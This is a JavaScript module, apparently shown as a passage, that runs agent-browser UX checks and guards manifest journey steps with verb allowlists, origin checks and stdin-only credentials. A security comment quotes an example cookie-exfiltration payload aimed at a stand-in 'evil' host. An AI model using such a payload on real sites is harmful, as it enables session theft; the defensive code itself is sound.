/**
 * ux-grill/collect.mjs — Stufe 1: the LLM-free mechanical run (PRD § 2 S2).
 *
 * Walks `routes × viewports` (and then the journeys) of a loaded ux-manifest
 * with `agent-browser`, writes the raw artefacts (screenshots, axe JSON,
 * measures JSON) under `.orchestrator/metrics/ux-grill/<run-id>/`, and turns the
 * measured values into fingerprint-stable findings via `schema.mjs`.
 *
 * Three hard properties this module is built around:
 *
 * 1. **Determinism** (PRD § 3 AC "zweimal läuft"): nothing runtime-varying —
 *    no timestamp, no run id, no absolute path — ever reaches a finding. Artefact
 *    pointers are stored run-dir RELATIVE in `evidence`, and `findings.jsonl` is
 *    written sorted by fingerprint, so two runs against the same build diff empty.
 * 2. **No secret ever lands on disk or argv** (PRD § 3 AC "nur die Env-NAMEN",
 *    SEC-008, #2298): persona credentials exist only as local variables. A step
 *    with a substituted credential reaches `agent-browser` as a one-item
 *    `batch` on the child's STDIN — argv is readable by every local user via
 *    `ps`, stdin is not. Substituted step text is never written to an
 *    artefact, a finding, a message or stderr; the batch reply is reduced to
 *    `success` before anything reads it. Step skips use the command verb and a
 *    fixed diagnostic. Right before such a step the page URL is re-read in the
 *    same session and must be on the base-url origin (#2330), because a
 *    click or a redirect can move the page between steps; a run with
 *    credentials refuses `wait --fn` page script outright (#2332).
 * 3. **One seam to the browser**: every `agent-browser` invocation goes through
 *    the injected `exec`. `defaultExec` is the only place in this module that
 *    touches `node:child_process`, and it always uses an argv ARRAY — a manifest
 *    value must never reach a shell (SEC-006/SEC-007 at the process boundary).
 *
 * Exports: CollectError, DEVICE_WIDTHS, JOURNEY_STEP_OVERRUN, STEP_VERBS,
 *   MIN_AGENT_BROWSER_VERSION, defaultExec, runCredentialStep, assertAgentBrowserVersion,
 *   sessionName, viewportLocator, journeyLocator, splitStepLine, assertStepArgv,
 *   readCommandPayload, readEvalPayload,
 *   findingsFromAxe, findingsFromTargets, findingFromOverflow, findingFromTitle,
 *   findingsFromErrors, journeyFindings, collect
 */

import fs from 'node:fs';
import path from 'node:path';

import { redactSpans } from '../redact-spans.mjs';
import {
  AXE_COLOR_CHECK_IDS,
  AXE_COLOR_SKIP_CALL,
  PRIMARY_ACTION_SKIP_CALL,
  CHECK_IDS,
  SEVERITY_BY_CHECK,
  SKIP_REASONS,
  UNMEASURED_EXIT_CODE,
  makeFinding,
  makeRunRecord,
  severityForAxeImpact,
} from './schema.mjs';
import {
  assertGuardedEnvsLoopback,
  assertLoopbackBaseUrl,
  displayName,
  resolvePersonaCredentials as defaultResolveCredentials,
} from './manifest.mjs';
import { hasHorizontalOverflow, parseEvalOutput, primaryActionEval, titleMatches } from './measures.mjs';
import {
  artefactStem,
  axeDir,
  findingsPath,
  makeRunId,
  measuresDir,
  runDirPath,
  screenshotName,
  screenshotsDir,
} from './paths.mjs';
import { appendRunRecord, routeCoverage } from './run-record.mjs';
import { execFile } from '../native-command.mjs';

/** Binary driven by this module. Resolved via PATH — the global install is `/opt/homebrew/bin/agent-browser`. */
const AGENT_BROWSER = 'agent-browser';

/** `execFile` stdout/stderr cap. A full-page axe JSON on a large route runs to a few MB. */
const EXEC_MAX_BUFFER = 16 * 1024 * 1024;

/** Per-command wall-clock cap. `agent-browser`'s own waits default to 25 s, so this only catches a wedged daemon. */
const EXEC_TIMEOUT_MS = 120_000;

// Re-read the document so a transition started by a finishing animation is
// included too. Decorative loops and paused animations need no settling time.
// BV-004 ceiling (#2190 item 9, #2357): when a finite animation cannot settle within
// 10 s, axe runs mid-animation and only its colour rules (AXE_COLOR_CHECK_IDS) count as
// unmeasured, because they would read mixed colours.
// Revisit-Trigger: a route at the cap needs its contrast measured, or another axe rule
// proves to change its verdict mid-animation.
const AXE_SETTLE_CEILING_MS = 10_000;
/** The eval's answer at the ceiling: a result, not an error. A page-side throw stays a failed measurement. */
const AXE_UNSETTLED = 'unsettled';
const AXE_SETTLED_EVAL = `(async () => {
  const deadline = performance.now() + ${AXE_SETTLE_CEILING_MS};
  while (true) {
    let latestRemaining = -1;
    for (const animation of document.getAnimations()) {
      if (animation.playState !== 'running') continue;
      const endTime = animation.effect?.getComputedTiming().endTime;
      if (!Number.isFinite(endTime)) continue;
      const current = animation.currentTime ?? 0;
      const rate = animation.playbackRate ?? 1;
      if (rate === 0) continue;
      const distance = rate < 0 ? current : endTime - current;
      const remaining = Math.max(0, distance) / Math.abs(rate);
      latestRemaining = Math.max(latestRemaining, remaining);
    }
    if (latestRemaining < 0) return null;
    const budget = deadline - performance.now();
    if (budget <= 0 || latestRemaining > budget) return '${AXE_UNSETTLED}';
    await new Promise(resolve => setTimeout(resolve, Math.min(latestRemaining || 32, budget)));
  }
})()`;

/**
 * How many steps a journey may run PAST its `max-steps` before we stop.
 *
 * Deliberate ceiling (BV-004): a journey that overshoots its budget is still
 * interesting — `journey-step-count` needs the real step count, and success
 * reached at `max-steps + 2` is a different finding from success never reached.
 * Four is enough to separate "slightly over budget" from "lost"; revisit if a
 * manifest ever declares a journey whose legitimate overshoot exceeds it.
 * @type {number}
 */
export const JOURNEY_STEP_OVERRUN = 4;

/**
 * The `agent-browser` verbs a journey step may use — an ALLOWLIST, because a
 * manifest is a sixth command-bearing surface beyond the five in
 * `.claude/rules/security.md` § Session Config Command Trust, and this one is
 * invisible to `hooks/pre-bash-destructive-guard.mjs`: `defaultExec` spawns via
 * `execFile` with `shell: false`, so no step argv ever reaches Bash.
 *
 * What the denied half of the CLI surface can do, all measured as ACCEPTED
 * before this allowlist existed (2026-09-12): `upload <sel> <any host path>`
 * and `cookies set --curl <file>` READ arbitrary host files into the page,
 * `download <sel> <path>` and `pdf <path>` WRITE arbitrary host paths,
 * `eval <js>` exfiltrates off-origin (`fetch('http://evil/?c='+document.cookie)`),
 * `connect <port>` retargets the run at a foreign browser, and `close --all`
 * kills every other agent's session on the machine.
 *
 * The list is the UI vocabulary a journey actually needs, each name verified
 * against `agent-browser --help` (v0.37.1, 2026-09-12). `screenshot` is
 * deliberately absent: `collect()` takes its own after each step.
 * @type {ReadonlySet<string>}
 */
export const STEP_VERBS = Object.freeze(new Set([
  'back',
  'check',
  'click',
  'dblclick',
  'drag',
  'fill',
  'find',
  'focus',
  'forward',
  'get',
  'hover',
  'is',
  'keyboard',
  'open',
  'press',
  'reload',
  'scroll',
  'scrollintoview',
  'select',
  'snapshot',
  'type',
  'uncheck',
  'wait',
]));

/**
 * The options a journey step may carry, per verb, with their arity (0 = flag,
 * 1 = takes the next token as its value) — a POSITIVE list (#2326). Every other
 * token with a leading `-` is refused, in either spelling (`--x v` or `--x=v`).
 *
 * Why a list and not a deny check: agent-browser parses its GLOBAL options
 * after any verb (`agent-browser --help`, 0.43.0, 2026-11-29), and several load
 * or write host files or retarget the run — `--init-script`, `--extension`,
 * `--config`, `--state`, `--profile`, `--executable-path`, `--cdp`,
 * `--download-path`, `--allow-file-access` — while `--headers <json>` swallows
 * a value. A step therefore gets only the options a manifest legitimately uses:
 * the template's readiness waits and `find`'s accessible-name filter.
 *
 * `wait --state` only takes the four selector states, because `--state <path>`
 * is also the global auth-state loader. `wait --download` is absent (writes a
 * host path, the class `download` left the verb list for). `wait --fn <js>`
 * stays for runs without credentials; it can run the same script `eval` could,
 * so a run with credentials refuses it ({@link assertNoPageScriptWithCredentials}, #2332).
 * @type {Readonly<Record<string, Readonly<Record<string, 0 | 1>>>>}
 */
const STEP_OPTIONS = Object.freeze({
  find: Object.freeze({ '--name': 1, '--exact': 0 }),
  wait: Object.freeze({ '--url': 1, '--load': 1, '--text': 1, '--fn': 1, '--state': 1 }),
});

/**
 * Verbs whose POSITIONAL tokens may carry a `${LOGIN_*}` placeholder (#2330):
 * the ones that type a value or open a checked URL. Census 2026-11-29 (`rg`
 * over the manifest template, SKILL.md and tests): only `fill` and `open` were
 * in use. Anywhere else — an option value such as `wait --fn <js>`, `click`,
 * `find --name` — page script or a selector would receive the value.
 * @type {ReadonlySet<string>}
 */
const CREDENTIAL_VERBS = Object.freeze(new Set(['fill', 'type', 'keyboard', 'select', 'open']));

/** A credential placeholder anywhere inside a token. */
const CREDENTIAL_PLACEHOLDER = /\$\{LOGIN_(EMAIL|PASSWORD)\}/;

/** `wait --state` values; anything else could be read as an auth-state file path. */
const WAIT_STATES = Object.freeze(new Set(['visible', 'hidden', 'attached', 'detached']));

/**
 * Expected viewport width (`VIEWPORT_WIDTH_EVAL`) per `agent-browser set device` name.
 *
 * MEASURED, never guessed (2026-09-12, agent-browser 0.37.1): each name was
 * applied to a page carrying `<meta name=viewport content="width=device-width,
 * initial-scale=1">` and `window.innerWidth` read back —
 * `iPhone 15` 393 · `iPhone 16` 393 · `iPhone 16 Pro` 402 · `iPhone 17` 402 ·
 * `iPad` 820 · `iPad Pro` 1024 · `Pixel 9` 412 · `Galaxy S25` 360. That is the
 * COMPLETE supported set the tool itself prints when handed an unknown name
 * ("Supported: iPhone 15, iPhone 16, iPhone 16 Pro, iPhone 17, iPad, iPad Pro,
 * Pixel 9, Galaxy S25", exit 1).
 *
 * Two measurement notes, both load-bearing: on a page WITHOUT a viewport meta
 * every one of these names measures 980 (the layout-viewport default), so a
 * width read from such a page proves nothing about the device; and an unknown
 * name leaves the PREVIOUS device in place, which is why an unlisted device
 * without an explicit `expected-width` is skipped rather than trusted
 * (PRD § 5 "set device kennt Gerätenamen nicht").
 * @type {Readonly<Record<string, number>>}
 */
export const DEVICE_WIDTHS = Object.freeze({
  'iPhone 15': 393,
  'iPhone 16': 393,
  'iPhone 16 Pro': 402,
  'iPhone 17': 402,
  iPad: 820,
  'iPad Pro': 1024,
  'Pixel 9': 412,
  'Galaxy S25': 360,
});

/** Characters `makeFinding` rejects inside a locator. */
const LOCATOR_UNSAFE = /[\n\r\0]/g;

/** Populated by {@link loadMeasures}; lets the pure helpers classify without an async hop. */
let classifyTargetSizeRef = null;
let measuresModule = null;

/**
 * Programmer / precondition error. Browser failures are NOT thrown — they are
 * recorded as `skipped` entries in the run-record (PRD § 4 `skipped[]`), because
 * a route that never loaded must not read as "clean" in the next compare run.
 */
export class CollectError extends Error {
  /**
   * @param {string} code - machine-readable cause, e.g. `'base-url-unreachable'`
   * @param {string} message - one-line human summary; never carries a secret value
   */
  constructor(code, message) {
    super(message);
    this.name = 'CollectError';
    this.code = code;
  }
}

/** Keep process failures distinct from CLI diagnostics, which may describe UX failures. */
function processFailureKind(error) {
  if (error?.signal) return 'signal';
  if (error?.killed || ['ABORT_ERR', 'ETIMEDOUT', 'ERR_CHILD_PROCESS_STDIO_MAXBUFFER'].includes(error?.code)) {
    return 'aborted';
  }
  const spawnSyscall = typeof error?.syscall === 'string' && error.syscall.startsWith('spawn ');
  if (spawnSyscall || ['ENOENT', 'EACCES'].includes(error?.code)) return 'spawn';
  return undefined;
}

const PROCESS_FAILURE_MESSAGES = Object.freeze({
  spawn: 'agent-browser could not start',
  signal: 'agent-browser was terminated by a signal',
  aborted: 'agent-browser execution was aborted',
});

/**
 * Spawn `agent-browser` with an argv ARRAY (never a shell string) and resolve —
 * not reject — on a non-zero exit, so the caller can record a skip.
 *
 * `opts.input` is written to the child's stdin and stdin is then closed — the
 * channel for anything that must not appear in argv (#2298). A child that
 * offers no stdin resolves as a `spawn` failure: the input is never retried
 * through argv.
 *
 * @param {string[]} args - argv passed verbatim to `agent-browser`
 * @param {{timeout?: number, cwd?: string, input?: string}} [opts]
 * @returns {Promise<{stdout: string, stderr: string, code: number, processFailure?: 'spawn'|'signal'|'aborted'}>}
 */
export function defaultExec(args, opts = {}) {
  return new Promise((resolve) => {
    const child = execFile(
      AGENT_BROWSER,
      args,
      { maxBuffer: EXEC_MAX_BUFFER, timeout: opts.timeout ?? EXEC_TIMEOUT_MS, cwd: opts.cwd },
      (error, stdout, stderr) => {
        const processFailure = processFailureKind(error);
        resolve({
          stdout: String(stdout ?? ''),
          stderr: String(stderr ?? ''),
          // Keep the numeric status contract for other commands.
          code: error ? (typeof error.code === 'number' ? error.code : 1) : 0,
          ...(processFailure ? { processFailure } : {}),
        });
      },
    );
    if (opts.input === undefined) return;
    if (!child?.stdin) {
      resolve({ stdout: '', stderr: '', code: 1, processFailure: 'spawn' });
      return;
    }
    // A child that dies before reading raises EPIPE here; its exit reaches the callback.
    child.stdin.on('error', () => {});
    child.stdin.end(opts.input);
  });
}

/**
 * `batch` options for a credential-bearing step. `--omit-command` keeps the
 * command (and so the value) out of the reply; `--bail` is moot for one item
 * but states the intent. Measured on agent-browser 0.43.0 (2026-11-29): reply
 * `[{"error":null,"index":0,"result":{…},"success":true}]` exit 0, a failing
 * item `[{"error":"Element not found: …","index":0,"result":null,"success":false}]`
 * exit 1, unreadable stdin a bare `{"error":…,"success":false}` exit 1; a
 * trailing `--session <name>` targets that session.
 */
const SECRET_STEP_BATCH = Object.freeze(['batch', '--bail', '--json', '--omit-command']);

/** Fixed, URL-free reasons for a refused credential step (#2330). */
const ORIGIN_REFUSAL = Object.freeze({
  unreadable: 'page origin unreadable',
  'off-origin': 'page is not on the base-url origin',
});

/**
 * Is the session's CURRENT page on `baseUrl`'s origin? (#2330)
 *
 * Reads `get url --json` and accepts only the measured shape — exit 0,
 * `success: true`, `data.url` a parseable URL (agent-browser 0.43.0, 2026-11-29:
 * `{"success":true,"data":{"lifecycle":{…},"url":"about:blank"},"error":null}`).
 * The origin test is {@link absoluteSameOrigin}, the one `open` tokens pass.
 * Opaque origins (`about:blank`, `data:`) serialise as `'null'` and never match.
 * Never throws.
 *
 * @returns {Promise<null|'unreadable'|'off-origin'>} `null` when on origin;
 *   `'unreadable'` for a throw, a process failure, or unreadable or unexpected
 *   output; `'off-origin'` for a readable URL on another or an opaque origin.
 *   Either key means: enter no credential.
 */
async function pageOnBaseOrigin(run, baseUrl) {
  const url = await readPageUrl(run);
  if (url === null) return 'unreadable';
  if (url.origin === 'null') return 'off-origin';
  try {
    absoluteSameOrigin(baseUrl, url.href);
    return null;
  } catch {
    return 'off-origin';
  }
}

/** The open page's URL, or `null` for a throw, a process failure or unexpected output. */
async function readPageUrl(run) {
  try {
    const result = await run(['get', 'url', '--json']);
    if (result?.code !== 0 || result?.processFailure) return null;
    const parsed = parseEvalOutput(result.stdout);
    const reply = parsed.ok ? parsed.value : null;
    const raw = reply && typeof reply === 'object' && reply.success === true ? reply.data?.url : undefined;
    return typeof raw === 'string' ? new URL(raw) : null;
  } catch {
    return null;
  }
}

/**
 * Where a route ended when that is not the page it asked for, else `null`. Only
 * the path (and a `#/` or `#!/` router path) is kept, never a query or a `;name=value`
 * parameter; another origin is named `off-origin` without its address. A slash at the
 * end is no redirect, nor is a `;jsessionid=` a server adds or the bare `#/` a hash
 * router adds to its start page.
 */
function redirectTarget(finalUrl, requested) {
  const asked = new URL(requested);
  if (finalUrl.origin !== asked.origin) return 'off-origin';
  const where = ({ pathname, hash }, dropped) => {
    const trim = (text) => text.replace(dropped, '').replace(/(?<=.)\/+$/, '');
    const route = /^#!?\/[^?#]*/.exec(hash)?.[0];
    return trim(pathname) + (route ? trim(route).replace(/^#!?$/, '') : '');
  };
  const session = /;jsessionid=[^/;]*/gi;
  return where(finalUrl, session) === where(asked, session) ? null : where(finalUrl, /;[^/]*/g);
}

/**
 * Run ONE already-validated step whose argv carries a substituted credential,
 * as a one-item batch over stdin, and answer in the `{success, data, error}`
 * envelope the step readers already understand.
 *
 * Before the batch, the page origin is re-read in the same session
 * ({@link pageOnBaseOrigin}, #2330): a click on a prepared link or an app
 * redirect can move the page off base-url between steps, and the value
 * would then be typed into a foreign page. A refusal answers `refused: <fixed
 * reason>` ({@link ORIGIN_REFUSAL}) and sends nothing. `open` is exempt: it
 * navigates to its own origin-checked URL ({@link assertStepArgv}), so the page
 * it leaves does not matter — and a fresh session measures `about:blank`,
 * which would refuse it.
 *
 * BV-004 ceiling: check and batch are two processes, so a navigation landing
 * between them still gets the value (TOCTOU) — an app redirect, or one an
 * earlier manifest step set off without script (a click on an existing
 * foreign link, `back`/`forward`/`reload`, `press Enter`). What a manifest can
 * no longer do is script a navigation or read a typed field: a run with
 * credentials refuses `wait --fn` before the browser starts
 * ({@link assertNoPageScriptWithCredentials}, #2332). Revisit-Trigger:
 * agent-browser gains an origin precondition for a command or batch item, or
 * a run reports a credential on a foreign origin.
 *
 * The reply's `error` and `result` are dropped: the CLI echoes selector text
 * into `error`, and nothing a credential step returns is needed beyond
 * `success`. Any reply that is not exactly one item fails closed.
 */
async function runSecretStep(run, argv, baseUrl) {
  const refusal = argv[0] === 'open' ? null : await pageOnBaseOrigin(run, baseUrl);
  if (refusal !== null) {
    return {
      stdout: `${JSON.stringify({ success: false, data: null, error: 'credential step refused' })}\n`,
      stderr: '',
      code: 1,
      refused: ORIGIN_REFUSAL[refusal],
    };
  }
  const result = await run(SECRET_STEP_BATCH, { input: JSON.stringify([argv]) });
  if (Object.hasOwn(PROCESS_FAILURE_MESSAGES, result?.processFailure)) {
    return { stdout: '', stderr: '', code: typeof result.code === 'number' && result.code !== 0 ? result.code : 1, processFailure: result.processFailure };
  }
  const parsed = parseEvalOutput(result?.stdout);
  const items = parsed.ok && Array.isArray(parsed.value) ? parsed.value : [];
  const success = result?.code === 0 && items.length === 1 && items[0]?.success === true;
  return {
    stdout: `${JSON.stringify({ success, data: null, error: success ? null : 'credential step failed' })}\n`,
    stderr: '',
    code: success ? 0 : 1,
  };
}

/**
 * Type ONE credential into a field for a caller outside `collect()` — the
 * `/ux-grill` bootstrap crawl (SKILL.md § 0.2). Deliberately narrow (#2298):
 *
 * - only `fill <selector> <value>`: `type` and other verbs can echo the text
 *   back, and the bootstrap runner's output lands in a transcript;
 * - the value goes over stdin via {@link runSecretStep}, never argv;
 * - the page must be on `baseUrl`'s origin right before the fill (#2330);
 *   a foreign or unreadable page answers `{ok: false}` and sends nothing;
 * - the answer is `{ok}` and nothing else — no stdout, no error text.
 *
 * Refusals throw {@link CollectError} `credential-step-invalid` with a fixed,
 * value-free message.
 *
 * @param {object} opts
 * @param {typeof defaultExec} [opts.exec]
 * @param {string} opts.session - the caller's own named agent-browser session
 * @param {string} opts.baseUrl - the app's base URL; required, with a non-opaque origin
 * @param {string[]} opts.argv - exactly `['fill', <selector>, <value>]`
 * @returns {Promise<{ok: boolean}>}
 */
export async function runCredentialStep({ exec = defaultExec, session, baseUrl, argv } = {}) {
  if (typeof session !== 'string' || !/^[A-Za-z0-9._-]+$/.test(session)) {
    throw new CollectError('credential-step-invalid', 'credential step needs a named session');
  }
  let baseOrigin = 'null';
  try {
    baseOrigin = new URL(String(baseUrl ?? '')).origin;
  } catch {
    // stays 'null' — refused below
  }
  if (baseOrigin === 'null') {
    throw new CollectError('credential-step-invalid', 'credential step needs the app base URL');
  }
  const valid = Array.isArray(argv) && argv.length === 3 && argv[0] === 'fill'
    && argv.every((token) => typeof token === 'string')
    && !argv[1].startsWith('-') && !argv[2].startsWith('-');
  if (!valid) {
    throw new CollectError('credential-step-invalid', 'credential step must be exactly `fill <selector> <value>`');
  }
  const run = (args, opts) => exec([...args, '--session', session], opts);
  try {
    return { ok: commandSucceeded(await runSecretStep(run, argv, baseUrl)) };
  } catch {
    return { ok: false };
  }
}

/**
 * Oldest agent-browser this module is measured against (#2327): the stdin
 * `batch --bail --json --omit-command` reply that carries every credential
 * step (#2298), the `get url --json` origin read (#2330) and the global-option
 * list behind `STEP_OPTIONS` (#2326) are all measured on 0.43.0.
 * @type {readonly [number, number, number]}
 */
export const MIN_AGENT_BROWSER_VERSION = Object.freeze([0, 43, 0]);
const MIN_VERSION_TEXT = MIN_AGENT_BROWSER_VERSION.join('.');

/**
 * Refuse an agent-browser older than {@link MIN_AGENT_BROWSER_VERSION} before
 * any session exists. `collect()` calls it; the bootstrap runner (SKILL.md
 * § 0.2) calls it before its first {@link runCredentialStep}.
 *
 * Measured reply (0.43.0, 2026-11-29): `agent-browser --version` prints
 * `agent-browser 0.43.0` and exits 0, with or without `--json`. Anything else
 * — a non-zero exit, a process failure, a throw, another shape — is NOT read
 * as "new enough": it stops as unmeasurable. The reply is never echoed.
 *
 * @param {{exec?: typeof defaultExec}} [opts]
 * @returns {Promise<void>}
 * @throws {CollectError} `agent-browser-too-old` or `agent-browser-version-unreadable`
 */
export async function assertAgentBrowserVersion({ exec = defaultExec } = {}) {
  let result = null;
  try {
    result = await exec(['--version']);
  } catch {
    // unreadable below
  }
  const match = result?.code === 0 && !result.processFailure
    ? /^agent-browser (\d+)\.(\d+)\.(\d+)(?:[-+]\S*)?$/.exec(String(result.stdout ?? '').trim())
    : null;
  if (!match) {
    throw new CollectError('agent-browser-version-unreadable', `agent-browser version is unreadable — cannot confirm ${MIN_VERSION_TEXT} or newer`);
  }
  const found = match.slice(1, 4).map(Number);
  const index = found.findIndex((part, i) => part !== MIN_AGENT_BROWSER_VERSION[i]);
  if (index !== -1 && found[index] < MIN_AGENT_BROWSER_VERSION[index]) {
    throw new CollectError('agent-browser-too-old', `agent-browser ${MIN_VERSION_TEXT} or newer is required`);
  }
}

/**
 * Deterministic fallback `agent-browser` session name.
 *
 * Used only when `session id --scope worktree --prefix uxgrill` is unavailable
 * (the daemon is the SSOT when it answers). Never the default (unnamed) session:
 * that one is shared with every other agent on the machine and would contaminate
 * the captures (PRD § 5 "Zwei Sessions teilen den agent-browser-Default-Daemon").
 *
 * @param {string} repoRoot - absolute repo root; its basename disambiguates hosts
 * @param {string} [runId] - appended when given, making the name unique per run
 * @returns {string} e.g. `'uxgrill-session-orchestrator-1757635200123-9f3a01'`
 */
export function sessionName(repoRoot, runId) {
  const slug = String(path.basename(repoRoot || 'repo'))
    .replace(/[^A-Za-z0-9._-]/g, '-')
    .replace(/-+/g, '-')
    .slice(0, 40);
  return runId ? `uxgrill-${slug}-${runId}` : `uxgrill-${slug}`;
}

/** Strip the characters `makeFinding` forbids, so a hostile selector cannot throw mid-run. */
function safeLocatorPart(value) {
  return String(value ?? '').replace(LOCATOR_UNSAFE, ' ');
}

/**
 * Route-check locator: `route|viewport|selector` (PRD § 2 S2).
 * @param {string} route
 * @param {string} viewportName
 * @param {string} selector
 * @returns {string}
 */
export function viewportLocator(route, viewportName, selector) {
  return `${safeLocatorPart(route)}|${safeLocatorPart(viewportName)}|${safeLocatorPart(selector)}`;
}

/**
 * Journey-check locator: `journey|viewport|<name>` (PRD § 2 S2).
 * @param {string} viewportName
 * @param {string} name - journey name
 * @returns {string}
 */
export function journeyLocator(viewportName, name) {
  return `journey|${safeLocatorPart(viewportName)}|${safeLocatorPart(name)}`;
}

/**
 * Quote-aware splitter for a manifest journey step line into an argv array.
 *
 * Named ceiling (BV-004): handles single quotes, double quotes and backslash
 * escapes ONLY. No variable expansion, no globbing, no `|`/`&&`/`;` operators,
 * no here-docs — a step line is an `agent-browser` invocation, not a shell
 * program, and the argv never reaches a shell. Revisit only if a manifest needs
 * a genuine shell construct, which would be a scope decision, not a parser bug.
 *
 * The leading `agent-browser` word is dropped when present, so both
 * `agent-browser click @e3` and `click @e3` are accepted.
 *
 * This function is a pure SPLITTER — the verb allowlist and the same-origin
 * check on `open` live in {@link assertStepArgv}, which every caller runs on
 * the result. Keeping them apart means the splitter stays testable without a
 * `base-url` and the guard has exactly one implementation.
 *
 * A step carrying its own `--session` is REFUSED (`step-session-override`): the
 * run's session is this module's isolation boundary — the captures, the error
 * buffer and the `close` in the `finally` all hang off it — and a step that
 * retargets it would drive (and then leave behind) somebody else's browser.
 * `collect()` appends its own `--session`; substituted tokens are checked again
 * by prepareStepArgv rather than relying on the CLI's option precedence.
 *
 * @param {string} line
 * @returns {string[]} argv tokens (possibly empty for a blank/comment line)
 * @throws {CollectError} code `step-session-override`
 */
export function splitStepLine(line) {
  const out = [];
  let current = '';
  let started = false;
  let quote = null;
  const text = String(line ?? '');
  for (let i = 0; i < text.length; i += 1) {
    const ch = text[i];
    if (quote) {
      if (ch === quote) quote = null;
      else if (ch === '\\' && quote === '"' && i + 1 < text.length) {
        i += 1;
        current += text[i];
      } else current += ch;
      continue;
    }
    const whitespace = /\s/.test(ch);
    if (ch === '"' || ch === "'") {
      quote = ch;
      started = true;
      continue;
    }
    if (ch === '\\' && i + 1 < text.length) {
      i += 1;
      current += text[i];
      started = true;
      continue;
    }
    if (whitespace) {
      if (started) out.push(current);
      current = '';
      started = false;
      continue;
    }
    current += ch;
    started = true;
  }
  if (started) out.push(current);
  if (out[0] === AGENT_BROWSER) out.shift();
  if (out.some((token) => token === '--session' || token.startsWith('--session='))) {
    throw new CollectError('step-session-override', 'step carries --session — steps run in the session collect() owns');
  }
  return out;
}

/**
 * Assert a split or credential-substituted step argv is inside the allowed vocabulary.
 *
 * Four rules, all DENY-shaped:
 *
 * 1. `argv[0]` must be in {@link STEP_VERBS}. The refused verb IS named in the
 *    message. prepareStepArgv validates it before substitution, so only a literal
 *    allowlisted verb reaches the later checks; the rest of argv is never named.
 * 2. Every token with a leading `-` must be an option {@link STEP_OPTIONS} lists
 *    for this verb, spelled exactly; an option with arity 1 consumes the next
 *    token, which must exist and must not start with `-` (#2326). Anything else
 *    is `step-option-not-allowed`, naming the verb but neither token nor value.
 *    A bare `--` is refused too — otherwise `open -- --headers x <url>` would
 *    hide options as positional text. Ceiling (BV-004): a `fill`/`type` text
 *    that itself starts with `-` cannot be typed; revisit when a journey needs one.
 * 3. EVERY positional token of an `open` step must land on `baseUrl`'s origin:
 *    a scheme-led token parsed on its own (with a base, `http:host/x` would read
 *    as a same-origin path), a `/`-rooted path resolved against `baseUrl`, the
 *    predicate `routes[].path` and `journeys[].start` pass. Anything else — a
 *    schemeless `host/path`, which agent-browser opens as `https://host/path` —
 *    is refused. Each location is REPLACED by its checked absolute URL, because
 *    agent-browser prepends `https://` to a raw `/x` and would open host `x`.
 *    A token that is exactly one `${LOGIN_*}` placeholder is checked and
 *    replaced on its substituted value. Without this rule `open` could walk
 *    the run — and its substituted credentials — onto a foreign page.
 * 4. A `${LOGIN_*}` placeholder may stand only in a positional token of
 *    {@link CREDENTIAL_VERBS}; anywhere else is `step-credential-not-allowed`
 *    (#2330) — inside `wait --fn <js>` the page script would get the value.
 *
 * `baseUrl` is REQUIRED: a guard whose predicate is optional is not a guard.
 * Callers MUST run the returned argv, never their input.
 *
 * @param {string[]} argv - split tokens, or substituted tokens with a prevalidated literal verb
 * @param {{baseUrl: string}} opts
 * @returns {string[]} the argv to run: unchanged, except `open` locations made absolute
 * @throws {CollectError} `step-verb-not-allowed`, `step-option-not-allowed`,
 *   `step-credential-not-allowed`, `step-open-off-origin`
 * @throws {TypeError} when `baseUrl` is absent
 */
export function assertStepArgv(argv, { baseUrl } = {}) {
  if (typeof baseUrl !== 'string' || baseUrl.length === 0) {
    throw new TypeError('assertStepArgv: baseUrl must be a non-empty string');
  }
  const tokens = Array.isArray(argv) ? argv : [];
  if (tokens.length === 0) return tokens;
  const verb = tokens[0];
  if (!STEP_VERBS.has(verb)) {
    throw new CollectError(
      'step-verb-not-allowed',
      'step verb is not in the allowed UI vocabulary',
    );
  }
  const options = Object.hasOwn(STEP_OPTIONS, verb) ? STEP_OPTIONS[verb] : {};
  const refuseOption = () => new CollectError(
    'step-option-not-allowed',
    `step \`${verb}\` carries an option outside its allowlist`,
  );
  const positional = [];
  for (let i = 1; i < tokens.length; i += 1) {
    const token = tokens[i];
    if (!token.startsWith('-')) {
      positional.push(i);
      continue;
    }
    if (!Object.hasOwn(options, token)) throw refuseOption();
    if (options[token] === 1) {
      const value = tokens[i + 1];
      if (value === undefined || value.startsWith('-')) throw refuseOption();
      if (verb === 'wait' && token === '--state' && !WAIT_STATES.has(value)) throw refuseOption();
      i += 1;
    }
  }
  // Rule 4 (#2330): a credential placeholder only in a positional value of a
  // verb that types or opens it — never in an option value (`wait --fn <js>`
  // would hand the value to page script) or a selector-only verb.
  const positionalSet = new Set(positional);
  for (let i = 1; i < tokens.length; i += 1) {
    if (CREDENTIAL_PLACEHOLDER.test(tokens[i]) && !(CREDENTIAL_VERBS.has(verb) && positionalSet.has(i))) {
      throw new CollectError(
        'step-credential-not-allowed',
        `step \`${verb}\` carries a credential placeholder outside a typed or opened value`,
      );
    }
  }
  if (verb === 'open') {
    if (positional.length === 0) {
      throw new CollectError('step-open-off-origin', 'step `open` needs a same-origin location');
    }
    // The CHECKED absolute URL replaces each location: agent-browser prepends
    // `https://` to a token without a scheme, so a raw `/fremd.example/x` would
    // open `https://fremd.example/x` (measured 0.43.0: a DNS lookup of that host).
    const normalized = [...tokens];
    for (const index of positional) {
      const location = tokens[index];
      // A token that IS exactly one credential placeholder is checked and
      // normalised on its substituted value (prepareStepArgv runs this again);
      // left literal it names no openable host. Anything around it is checked as written.
      if (/^\$\{LOGIN_(EMAIL|PASSWORD)\}$/.test(location)) continue;
      if (/^[A-Za-z][A-Za-z0-9+.-]*:/.test(location)) {
        // Parsed WITHOUT the base: with one, `http:host/x` is a same-origin path,
        // while the raw token names `http://host/x`.
        normalized[index] = absoluteSameOrigin(baseUrl, location);
      } else if (location.startsWith('/')) {
        // Throws with the URL absent from the message — see resolveWithinOrigin.
        normalized[index] = resolveWithinOrigin(baseUrl, location, { code: 'step-open-off-origin', subject: 'step `open`' });
      } else {
        throw new CollectError('step-open-off-origin', 'step `open` needs an absolute URL or a /-rooted path');
      }
    }
    return normalized;
  }
  return tokens;
}

/**
 * Read the payload of an `agent-browser <cmd> --json` result.
 *
 * MEASURED envelope (2026-09-12, v0.37.1) — the reason this is not a bare
 * `JSON.parse`, and the reason a failure cannot be read off the exit code alone:
 *
 * ```
 * $ agent-browser get title --json   → {"success":true,"data":{…,"title":"Hello"},"error":null}
 * $ agent-browser errors --json      → {"success":true,"data":{"errors":[],…},"error":null}
 * $ agent-browser eval "throw 1" --json
 *                                    → {"success":false,"data":null,"error":"…"}   EXIT CODE 0
